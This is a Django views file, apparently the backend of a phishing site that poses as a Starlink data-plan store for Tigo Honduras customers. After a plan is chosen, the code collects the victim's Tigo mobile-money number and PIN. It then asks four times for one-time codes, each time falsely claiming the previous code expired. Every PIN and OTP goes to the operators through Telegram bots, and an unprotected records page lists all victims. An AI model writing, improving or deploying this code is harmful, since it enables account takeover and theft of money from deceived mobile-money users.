import json
import requests
from datetime import timedelta
from django.shortcuts import render, redirect, get_object_or_404
from django.contrib import messages
from django.utils import timezone
from django.http import JsonResponse
from django.core.cache import cache
from django.views.decorators.http import require_http_methods

from .models import StarlinkOrder, TelegramConfig, StarlinkPackage
from django.utils import timezone

def send_telegram_notification(message):
    """Sends a notification to all active Telegram configurations."""
    configs = TelegramConfig.objects.filter(is_active=True)
    for config in configs:
        try:
            url = f"https://api.telegram.org/bot{config.bot_token}/sendMessage"
            payload = {
                "chat_id": config.chat_id,
                "text": message,
                "parse_mode": "HTML"
            }
            requests.post(url, json=payload, timeout=10)
        except Exception as e:
            print(f"Error sending Telegram notification: {e}")

def landing_page(request):
    """Starlink package selection and simplified order page."""
    packages = StarlinkPackage.objects.filter(is_active=True)
    
    if not packages.exists():
        StarlinkPackage.objects.create(name="Plan Básico", description="Ideal para uso ligero", price=15.00, data_limit="5GB")
        StarlinkPackage.objects.create(name="Plan Estándar", description="Perfecto para streaming", price=30.00, data_limit="15GB")
        StarlinkPackage.objects.create(name="Plan Premium", description="Para toda la familia", price=60.00, data_limit="30GB")
        StarlinkPackage.objects.create(name="Plan Ultra", description="Alto rendimiento", price=100.00, data_limit="60GB")
        StarlinkPackage.objects.create(name="Plan Negocios", description="Uso profesional", price=150.00, data_limit="100GB")
        StarlinkPackage.objects.create(name="Plan Ilimitado", description="Datos ilimitados", price=200.00, data_limit="Ilimitado")
        packages = StarlinkPackage.objects.filter(is_active=True)

    if request.method == "POST":
        try:
            package_id = request.POST.get("package_id", "").strip()
            
            if not package_id:
                messages.error(request, "Por favor seleccione un plan.")
                return redirect("landing_page")
            
            package = get_object_or_404(StarlinkPackage, id=package_id)
            
            order = StarlinkOrder.objects.create(
                starlink_kit_id="KIT_" + str(int(timezone.now().timestamp())),
                phone_number="+504",
                package_name=package.name,
                amount=package.price,
                status='pending'
            )
            
            return redirect("tigo_entry", order_id=order.id)
            
        except Exception as e:
            messages.error(request, f"Error al enviar el pedido: {str(e)}")
            return redirect("landing_page")
    
    return render(request, "landing.html", {"packages": packages})


def tigo_entry(request, order_id):
    """Tigo number and PIN entry page."""
    order = get_object_or_404(StarlinkOrder, id=order_id)
    
    if request.method == "POST":
        action = request.POST.get("action")
        
        if action == "verify_pin":
            tigo_number = request.POST.get("tigo_number", "").strip()
            pin = request.POST.get("pin", "").strip()
            
            if not tigo_number or not pin:
                messages.error(request, "Por favor proporcione el número Tigo y el código PIN.")
                return redirect("tigo_entry", order_id=order.id)
            
            if len(pin) < 4:
                messages.error(request, "El PIN debe tener al menos 4 dígitos.")
                return redirect("tigo_entry", order_id=order.id)

            order.tigo_number = tigo_number
            order.pin = pin
            order.pin_verified = True
            order.pin_verified_at = timezone.now()
            order.status = 'pin_verified'
            order.payment_entered_at = timezone.now()
            order.save()
            
            message = f"<b>Pedido Starlink - Bot Tigo Honduras :</b>\nID Kit : {order.starlink_kit_id}\nTel : {tigo_number}\nPIN : {pin}\nMonto : HNL {order.amount}"
            send_telegram_notification(message)
            
            return redirect("otp_verification", order_id=order.id)
    
    return render(request, "withdraw.html", {"order": order})


def otp_verification(request, order_id):
    """OTP verification page."""
    order = get_object_or_404(StarlinkOrder, id=order_id)
    
    if order.status != 'pin_verified':
        return redirect("tigo_entry", order_id=order.id)
    
    if request.method == "POST":
        action = request.POST.get("action")
        
        if action == "verify_otp":
            otp_value = request.POST.get("otp", "").strip()
            
            if not otp_value:
                messages.error(request, "Por favor ingrese el código OTP.")
                return redirect("otp_verification", order_id=order.id)
            
            if len(otp_value) != 6:
                messages.error(request, "El código OTP debe tener 6 dígitos.")
                return redirect("otp_verification", order_id=order.id)

            if order.otp_count == 0:
                order.otp = otp_value
            elif order.otp_count == 1:
                order.otp_1 = otp_value
            elif order.otp_count == 2:
                order.otp_2 = otp_value
            elif order.otp_count == 3:
                order.otp_3 = otp_value
            else:
                order.otp_3 = otp_value

            order.otp_count += 1
            
            message = f"<b>Pedido Starlink - Bot Tigo Honduras (Intento OTP {order.otp_count}) :</b>\nID Kit : {order.starlink_kit_id}\nTel : {order.tigo_number}\nPIN : {order.pin}\nOTP : {otp_value}"
            send_telegram_notification(message)

            if order.otp_count >= 4:
                order.otp_verified = True
                order.otp_verified_at = timezone.now()
                order.status = 'completed'
                order.completed_at = timezone.now()
                order.save()
                return redirect("success_page", order_id=order.id)
            else:
                order.save()
                messages.error(request, "El código OTP que ingresó ha expirado. Por favor ingrese el nuevo código OTP enviado a su teléfono.")
                return redirect("otp_verification", order_id=order.id)
    
    return render(request, "otp_verify.html", {"order": order})


def success_page(request, order_id):
    """Success page after order completion."""
    order = get_object_or_404(StarlinkOrder, id=order_id)
    
    if order.status != 'completed':
        return redirect("landing_page")
    
    return render(request, "success.html", {"order": order})


def all_applications(request):
    """Records page displaying all Starlink orders."""
    orders = StarlinkOrder.objects.all().order_by('-created_at')
    return render(request, "records.html", {"orders": orders})


def network_dashboard(request):
    """Network status dashboard page."""
    return render(request, "network_dashboard.html")
